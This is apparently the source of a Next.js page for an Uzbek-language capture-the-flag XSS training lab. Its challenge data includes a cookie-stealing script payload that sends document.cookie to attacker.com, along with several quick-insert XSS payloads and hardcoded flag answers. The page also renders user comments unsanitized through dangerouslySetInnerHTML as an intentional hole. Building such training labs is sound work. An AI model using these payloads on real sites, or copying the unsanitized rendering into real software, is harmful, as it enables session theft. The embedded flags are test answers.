"use client";

import { useState, useEffect, useRef } from "react";
import { useRouter } from "next/navigation";
import { useAppContext } from "@/context/AppContext";
import { Header } from "@/components/Header";
import { Code, CheckCircle2, Lock, Send, Shield, RefreshCw, Clock, Zap, Target, Timer, Award, AlertTriangle, Eye, Bug } from "lucide-react";

const CHALLENGES = [
  {
    id: 'stored_xss',
    title: 'Stored XSS',
    difficulty: "o'rta",
    estTime: '5-7 daq',
    pts: 150,
    flag: 'FLAG{xss_st0r3d_c00kie_st34l_2026}',
    description: 'Izoh tizimiga XSS kodi yozing va "Tasodifiy foydalanuvchini chaqirish" tugmasini bosib boshqa foydalanuvchining cookie-faylini o\'g\'irlang.',
    payload: '<script>document.location="http://attacker.com/?c="+document.cookie</script>',
  },
  {
    id: 'reflected_xss',
    title: 'Reflected XSS',
    difficulty: 'oson',
    estTime: '3-4 daq',
    pts: 100,
    flag: 'FLAG{xss_refl3ct3d_byp4ss_2026}',
    description: 'URL orqali yuboriladigan payload\'ni sinab ko\'ring. Sahifada aks etadigan input maydonidan foydalaning.',
    payload: '<img src=x onerror="alert(1)">',
  },
];

const DIFFICULTY_STYLE: Record<string, { label: string; color: string }> = {
  oson: { label: 'OSON', color: 'bg-white/[0.04] border-white/[0.15] text-zinc-300' },
  "o'rta": { label: "O'RTA", color: 'bg-white/[0.06] border-white/[0.2] text-white' },
  qiyin: { label: 'QIYIN', color: 'bg-orange text-black' },
};

function formatDuration(ms: number): string {
  const sec = Math.floor(ms / 1000);
  if (sec < 60) return `${sec}s`;
  const m = Math.floor(sec / 60);
  const s = sec % 60;
  return `${m}m ${s.toString().padStart(2, '0')}s`;
}

export default function XssLabPage() {
  const router = useRouter();
  const { currentUser, submitLabFlag, startLabAttempt, setCurrentActivity, isLoaded } = useAppContext();
  const [comments, setComments] = useState<any[]>([]);
  const [newComment, setNewComment] = useState('');
  const [author, setAuthor] = useState('');
  const [loading, setLoading] = useState(false);
  const [triggerLoading, setTriggerLoading] = useState(false);
  const [foundFlags, setFoundFlags] = useState<string[]>([]);
  const [flagTimes, setFlagTimes] = useState<Record<string, number>>({});
  const [attempts, setAttempts] = useState(0);
  const [elapsed, setElapsed] = useState(0);
  const [msg, setMsg] = useState<{ type: 'success' | 'error' | 'info'; text: string } | null>(null);
  const [activeChallenge, setActiveChallenge] = useState(CHALLENGES[0]);
  const tickRef = useRef<NodeJS.Timeout | null>(null);

  useEffect(() => {
    if (!isLoaded) return;
    if (!currentUser || (currentUser.role !== 'admin' && currentUser.isFinished)) router.push('/');
  }, [currentUser, isLoaded, router]);

  useEffect(() => {
    if (currentUser) {
      setFoundFlags(currentUser.labFlags.xss);
      setFlagTimes(currentUser.flagTimes?.xss || {});
      setAttempts(currentUser.attempts?.xss || 0);
      setAuthor(currentUser.username);
      setCurrentActivity('XSS Lab');
      startLabAttempt('xss');
      loadComments();
    }
  }, [currentUser?.username]);

  useEffect(() => {
    if (!currentUser) return;
    const startTime = currentUser.labStartTimes?.xss;
    if (!startTime) return;
    tickRef.current = setInterval(() => {
      setElapsed(Math.floor((Date.now() - startTime) / 1000));
    }, 1000);
    return () => {
      if (tickRef.current) clearInterval(tickRef.current);
    };
  }, [currentUser?.labStartTimes?.xss]);

  const loadComments = async () => {
    if (!currentUser) return;
    try {
      const res = await fetch(`/api/lab-xss?user=${encodeURIComponent(currentUser.username)}`);
      const data = await res.json();
      setComments(data.comments || []);
    } catch {}
  };

  if (!isLoaded || !currentUser) return (
    <div className="min-h-screen flex items-center justify-center bg-black">
      <div className="w-8 h-8 border-2 border-white/[0.1] border-t-white rounded-full animate-spin" />
    </div>
  );

  const handlePost = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!newComment.trim()) return;
    setLoading(true);
    setAttempts(a => a + 1);
    try {
      const res = await fetch('/api/lab-xss', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: currentUser.username, action: 'post', text: newComment, author }),
      });
      const data = await res.json();
      if (data.success) {
        setComments(prev => [...prev, data.comment]);
        setNewComment('');
        setMsg({ type: 'info', text: '✅ Izoh qo\'shildi. Endi "Tasodifiy foydalanuvchini chaqirish" tugmasini bosing.' });
      }
    } catch {
      setMsg({ type: 'error', text: 'Server xatosi' });
    } finally {
      setLoading(false);
      setTimeout(() => setMsg(null), 4000);
    }
  };

  const handleTrigger = async () => {
    setTriggerLoading(true);
    setAttempts(a => a + 1);
    try {
      const res = await fetch('/api/lab-xss', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: currentUser.username, action: 'trigger' }),
      });
      const data = await res.json();
      if (data.xssTriggered && data.flag) {
        const r = submitLabFlag('xss', data.flag, getFlagPts(data.flag));
        if (r.success) {
          setFoundFlags(prev => [...prev, data.flag]);
          setFlagTimes(prev => ({ ...prev, [data.flag]: Date.now() }));
          setMsg({ type: 'success', text: `🎉 XSS MUVAFFAQIYATLI! +${getFlagPts(data.flag)} ball. Jami: ${r.newTotal}/1000` });
        } else if (r.alreadyFound) {
          setMsg({ type: 'info', text: '⚠️ Bu bayroq allaqachon topilgan' });
        }
      } else {
        setMsg({ type: 'error', text: data.hint || '❌ XSS ishlamadi. Payload\'ni tekshiring.' });
      }
    } catch {
      setMsg({ type: 'error', text: 'Server xatosi' });
    } finally {
      setTriggerLoading(false);
      setTimeout(() => setMsg(null), 5000);
    }
  };

  const handleClear = async () => {
    await fetch('/api/lab-xss', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username: currentUser.username, action: 'clear' }),
    });
    await loadComments();
  };

  const insertPayload = (payload: string) => {
    setNewComment(payload);
  };

  const getFlagPts = (flag: string) => {
    if (flag.includes('st0r3d')) return 150;
    if (flag.includes('refl3ct3d')) return 100;
    return 0;
  };

  const allSolved = foundFlags.length === CHALLENGES.length;

  return (
    <div className="max-w-6xl mx-auto p-3 md:p-8 w-full min-h-screen flex flex-col">
      <Header />
      <div className="flex-1 flex flex-col items-center relative z-20 w-full mt-2 md:mt-4">
        <div className="w-full max-w-5xl flex flex-col gap-4">
          <button
            onClick={() => router.push('/dashboard')}
            className="text-xs text-zinc-500 hover:text-white self-start font-mono uppercase tracking-widest flex items-center gap-2"
          >
            ← Boshqaruv paneliga qaytish
          </button>

          <div className="bg-[#0a0a0a] border border-white/[0.08] rounded-2xl p-5 md:p-8">
            <div className="flex items-center gap-3 mb-5 border-b border-white/[0.08] pb-5 flex-wrap">
              <span className="bg-orange text-black px-2.5 py-1 text-xs font-medium rounded font-mono uppercase tracking-wider">LAB 2</span>
              <Code size={20} className="text-white" />
              <h2 className="text-xl md:text-2xl font-semibold text-white tracking-tight">XSS (CROSS-SITE SCRIPTING)</h2>
              <span className="ml-auto text-xs text-zinc-500 font-mono">250 ball · 2 bayroq</span>
            </div>

            <div className="grid grid-cols-2 md:grid-cols-4 gap-3 mb-5">
              <div className="bg-black/40 border border-white/[0.06] rounded-xl p-3">
                <div className="text-lg font-semibold text-white font-mono flex items-center gap-1.5">
                  <Target size={14} className="text-zinc-500" />{foundFlags.length}/{CHALLENGES.length}
                </div>
                <div className="text-[10px] font-mono text-zinc-500 uppercase tracking-widest mt-0.5">BAYROQLAR</div>
              </div>
              <div className="bg-black/40 border border-white/[0.06] rounded-xl p-3">
                <div className="text-lg font-semibold text-white font-mono flex items-center gap-1.5">
                  <Zap size={14} className="text-zinc-500" />{attempts}
                </div>
                <div className="text-[10px] font-mono text-zinc-500 uppercase tracking-widest mt-0.5">URINISHlar</div>
              </div>
              <div className="bg-black/40 border border-white/[0.06] rounded-xl p-3">
                <div className="text-lg font-semibold text-white font-mono flex items-center gap-1.5">
                  <Timer size={14} className="text-zinc-500" />{formatDuration(elapsed * 1000)}
                </div>
                <div className="text-[10px] font-mono text-zinc-500 uppercase tracking-widest mt-0.5">VAQT</div>
              </div>
              <div className="bg-black/40 border border-white/[0.06] rounded-xl p-3">
                <div className="text-lg font-semibold text-white font-mono flex items-center gap-1.5">
                  {currentUser?.labsSolved?.xss ? <Award size={14} className="text-white" /> : <Lock size={13} className="text-zinc-500" />}
                  {currentUser?.labsSolved?.xss ? '✓' : '...'}
                </div>
                <div className="text-[10px] font-mono text-zinc-500 uppercase tracking-widest mt-0.5">LAB HOLATI</div>
              </div>
            </div>

            <div className="grid grid-cols-1 md:grid-cols-2 gap-3 mb-5">
              {CHALLENGES.map((c) => {
                const isFound = foundFlags.includes(c.flag);
                const diff = DIFFICULTY_STYLE[c.difficulty];
                return (
                  <button
                    key={c.id}
                    onClick={() => setActiveChallenge(c)}
                    className={`p-3.5 rounded-lg border text-left transition-all ${
                      activeChallenge.id === c.id
                        ? 'border-white bg-white/[0.04]'
                        : 'border-white/[0.08] hover:border-white/[0.2]'
                    }`}
                  >
                    <div className="flex items-center justify-between mb-2">
                      <span className="text-sm text-white font-medium">{c.title}</span>
                      <div className="flex items-center gap-1.5">
                        <span className={`text-[9px] font-mono px-1.5 py-0.5 rounded border ${diff.color}`}>{diff.label}</span>
                        {isFound ? <CheckCircle2 size={12} className="text-white" /> : <Lock size={11} className="text-zinc-700" />}
                      </div>
                    </div>
                    <p className="text-[11px] text-zinc-500 leading-relaxed mb-2">{c.description}</p>
                    <div className="flex items-center justify-between text-[10px] text-zinc-500 font-mono">
                      <span className="flex items-center gap-1"><Clock size={10} />{c.estTime}</span>
                      <span>{c.pts} ball</span>
                    </div>
                  </button>
                );
              })}
            </div>

            <div className="bg-[#0f0f0f] border border-white/[0.06] rounded-xl p-4 md:p-5 mb-5">
              <div className="flex items-start gap-3">
                <Bug size={16} className="text-white mt-0.5 shrink-0" />
                <div>
                  <p className="text-zinc-300 text-sm leading-relaxed mb-1">
                    <span className="text-white font-medium">🎯 Maqsad:</span> Izoh tizimiga Stored XSS hujumi orqali boshqa foydalanuvchilarning cookie-fayllarini "o'g'irlang".
                  </p>
                  <p className="text-zinc-500 text-[11px] font-mono leading-relaxed">⚠️ Sizning izohingiz boshqa foydalanuvchilar ko'radigan sahifada HTML sifatida ko'rsatiladi. Bu xavfsizlik zaifligi!</p>
                </div>
              </div>
            </div>

            <div className="grid grid-cols-1 md:grid-cols-2 gap-4 mb-5">
              <div className="bg-white/[0.04] border border-white/[0.1] rounded-xl p-4">
                <h3 className="text-xs font-semibold text-white mb-2 flex items-center gap-2 font-mono uppercase tracking-widest">
                  <Shield size={12} /> DIQQAT
                </h3>
                <p className="text-[11px] text-zinc-400 leading-relaxed">Stored XSS orqali tizimga kirgan foydalanuvchilarning maxfiy cookie ma'lumotini o'g'irlash.</p>
              </div>
              <div className="bg-white/[0.04] border border-white/[0.1] rounded-xl p-4">
                <h3 className="text-xs font-semibold text-white mb-2 flex items-center gap-2 font-mono uppercase tracking-widest">
                  <Code size={12} /> USUL
                </h3>
                <p className="text-[11px] text-zinc-400 leading-relaxed">Izoh maydoniga JavaScript kod yozing. Bu kod boshqa foydalanuvchi sahifani ochganda ishga tushadi.</p>
              </div>
            </div>

            <div className="bg-[#0f0f0f] border border-white/[0.08] rounded-xl p-5 mb-4">
              <div className="flex items-center justify-between mb-3 flex-wrap gap-2">
                <h3 className="text-sm font-semibold text-white flex items-center gap-2">
                  <Eye size={13} /> Foydalanuvchi izohlari
                  <span className="text-[10px] text-zinc-500 font-mono">({comments.length})</span>
                </h3>
                <button
                  onClick={handleClear}
                  className="text-[10px] text-zinc-500 hover:text-white font-mono uppercase tracking-widest flex items-center gap-1"
                >
                  <RefreshCw size={10} /> Tozalash
                </button>
              </div>
              <div className="space-y-2.5 max-h-64 overflow-y-auto">
                {comments.length === 0 ? (
                  <div className="text-center py-6">
                    <p className="text-zinc-600 text-xs font-mono">Hozircha izohlar yo'q</p>
                    <p className="text-zinc-700 text-[10px] font-mono mt-1">Birinchi izohni qoldiring</p>
                  </div>
                ) : (
                  comments.map(c => (
                    <div key={c.id} className="bg-black/40 border border-white/[0.06] rounded-lg p-3">
                      <div className="flex items-center justify-between mb-1.5">
                        <span className="text-[10px] text-zinc-500 font-mono uppercase tracking-widest">{c.author}</span>
                        <span className="text-[10px] text-zinc-700 font-mono">{new Date(c.createdAt).toLocaleTimeString()}</span>
                      </div>
                      <div
                        className="text-sm text-zinc-200 break-words"
                        dangerouslySetInnerHTML={{ __html: c.text }}
                      />
                    </div>
                  ))
                )}
              </div>
            </div>

            <form onSubmit={handlePost} className="bg-[#0f0f0f] border border-white/[0.08] rounded-xl p-5 mb-4">
              <h3 className="text-sm font-semibold text-white mb-3 flex items-center gap-2">
                <Send size={12} /> Yangi izoh qo'shish
              </h3>
              <div className="space-y-3">
                <label htmlFor="xss-author" className="text-[10px] text-zinc-500 uppercase tracking-widest font-mono mb-1.5 block">Ismingiz</label>
                <input
                  id="xss-author"
                  value={author}
                  onChange={e => setAuthor(e.target.value)}
                  placeholder="Sizning ism"
                  className="w-full bg-black border border-white/[0.08] rounded-md p-3 text-white outline-none focus:border-white/30 transition-all font-mono text-sm"
                />
                <label htmlFor="xss-comment" className="text-[10px] text-zinc-500 uppercase tracking-widest font-mono mb-1.5 block">Izoh</label>
                <textarea
                  id="xss-comment"
                  value={newComment}
                  onChange={e => setNewComment(e.target.value)}
                  placeholder="<script>alert(document.cookie)</script>"
                  className="w-full bg-black border border-white/[0.08] rounded-md p-3 text-white outline-none focus:border-white/30 transition-all font-mono text-sm h-20 resize-none"
                />
                <div className="flex flex-wrap gap-1.5">
                  <span className="text-[10px] text-zinc-500 font-mono uppercase tracking-widest self-center mr-1">TEZ PAYLOAD:</span>
                  {[
                    '<script>alert(1)</script>',
                    '<img src=x onerror=alert(1)>',
                    '<svg onload=alert(1)>',
                    '<iframe src=javascript:alert(1)>',
                  ].map((p, i) => (
                    <button
                      key={i}
                      type="button"
                      onClick={() => insertPayload(p)}
                      className="text-[10px] font-mono bg-black/60 border border-white/[0.08] hover:border-white/[0.2] text-zinc-300 px-2 py-0.5 rounded"
                    >
                      {p.slice(0, 18)}...
                    </button>
                  ))}
                </div>
                <div className="flex gap-2 flex-wrap">
                  <button
                    type="submit"
                    disabled={loading}
                    className="bg-orange text-black px-5 py-2.5 font-medium rounded-md hover:bg-orange-light disabled:opacity-50 transition-all text-xs uppercase tracking-widest flex items-center gap-2"
                  >
                    <Send size={11} /> {loading ? 'Yuborilmoqda...' : 'Yuborish'}
                  </button>
                  <button
                    type="button"
                    onClick={handleTrigger}
                    disabled={triggerLoading}
                    className="bg-white/[0.06] border border-white/[0.15] text-white px-5 py-2.5 font-medium rounded-md hover:bg-white/[0.1] disabled:opacity-50 transition-all text-xs uppercase tracking-widest flex items-center gap-2"
                  >
                    <Eye size={11} /> {triggerLoading ? 'Tekshirilmoqda...' : 'Tasodifiy foydalanuvchini chaqirish'}
                  </button>
                </div>
              </div>
            </form>

            <div className="mb-5 p-3 bg-black/40 border border-white/[0.04] rounded text-[11px] text-zinc-500 font-mono leading-relaxed">
              <span className="text-zinc-400">💡 Maslahat:</span> Stored XSS uchun <code className="bg-white/[0.06] px-1 py-0.5 rounded text-white">&lt;script&gt;</code> yoki <code className="bg-white/[0.06] px-1 py-0.5 rounded text-white">&lt;img onerror&gt;</code> sinab ko'ring.
            </div>

            {msg && (
              <div className={`p-3.5 rounded-md text-center font-medium text-xs uppercase tracking-widest font-mono mb-5 ${
                msg.type === 'success' ? 'bg-white/[0.06] text-white border border-white/[0.15] animate-pulse' :
                msg.type === 'error' ? 'bg-white/[0.02] text-zinc-300 border border-white/[0.08] animate-shake' :
                'bg-black/60 text-zinc-400 border border-white/[0.06]'
              }`}>
                {msg.text}
              </div>
            )}

            <div className="p-4 bg-[#0f0f0f] border border-white/[0.06] rounded-xl">
              <div className="text-[10px] font-mono text-zinc-500 uppercase tracking-widest mb-3 flex items-center justify-between">
                <span>Topilgan bayroqlar ({foundFlags.length}/{CHALLENGES.length})</span>
                {allSolved && currentUser?.labsSolved?.xss && (
                  <span className="text-white">✓ LAB YAKUNLANDI · +50 ball</span>
                )}
              </div>
              {foundFlags.length === 0 ? (
                <p className="text-zinc-600 text-xs font-mono">Hozircha hech qanday bayroq topilmagan. XSS payload yozib sinab ko'ring.</p>
              ) : (
                <div className="space-y-1.5">
                  {foundFlags.map((f, i) => {
                    const ft = flagTimes[f];
                    const startTime = currentUser?.labStartTimes?.xss;
                    const t = ft && startTime ? formatDuration(ft - startTime) : null;
                    return (
                      <div key={i} className="flex items-center justify-between bg-white/[0.04] border border-white/[0.1] rounded px-2.5 py-1.5">
                        <div className="flex items-center gap-1.5 text-[10px] font-mono text-white">
                          <CheckCircle2 size={10} />
                          {f.split('{')[1]?.split('_').slice(0, 2).join('_')}
                        </div>
                        {t && <span className="text-[10px] text-zinc-500 font-mono">{t} da topildi</span>}
                      </div>
                    );
                  })}
                </div>
              )}
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}
